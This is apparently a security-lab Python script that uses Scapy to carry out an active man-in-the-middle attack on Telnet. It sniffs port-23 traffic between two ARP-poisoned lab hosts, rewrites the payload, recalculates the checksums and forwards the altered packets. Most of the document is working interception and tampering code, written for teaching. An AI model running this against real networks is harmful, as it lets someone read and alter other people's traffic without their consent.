"""
Task 2 -- Active MITM: Intercepting and Modifying Live Telnet Traffic

Run from Host M, AFTER:
  1. task2_mitm_poison.py has poisoned both A and B
  2. Kernel IP forwarding has been turned OFF on Host M:
         sysctl -w net.ipv4.ip_forward=0

With kernel forwarding disabled, this script becomes the ONLY thing
keeping the A <-> B connection alive. It sniffs every Telnet packet
(port 23), and if it carries readable data, replaces every lowercase
'e' with 'z' before manually re-sending the (now-altered) packet on
to its real destination -- proving an attacker in a MITM position can
tamper with live data, not just observe it.

Checksums are recalculated after modification so the altered packets
are still accepted as valid by the receiving host.
"""

from scapy.all import *

A_IP, A_MAC = "10.9.0.5", "02:42:0a:09:00:05"
B_IP, B_MAC = "10.9.0.6", "02:42:0a:09:00:06"


def tamper(pkt):
    if pkt.haslayer(TCP) and pkt.haslayer(Raw):
        load = pkt[Raw].load
        new_load = load.replace(b"e", b"z")

        if new_load != load:
            print(f"Modifying packet: {load} -> {new_load}")

        pkt[Raw].load = new_load
        # Force checksums to recalculate since we changed the payload
        del pkt[IP].chksum
        del pkt[TCP].chksum

    # Re-send the (possibly modified) packet onward at Layer 3 --
    # since kernel forwarding is off, WE are now the router
    send(pkt[IP], verbose=0)


sniff(
    filter="tcp port 23 and (host 10.9.0.5 or host 10.9.0.6)",
    prn=tamper,
    store=0,
)
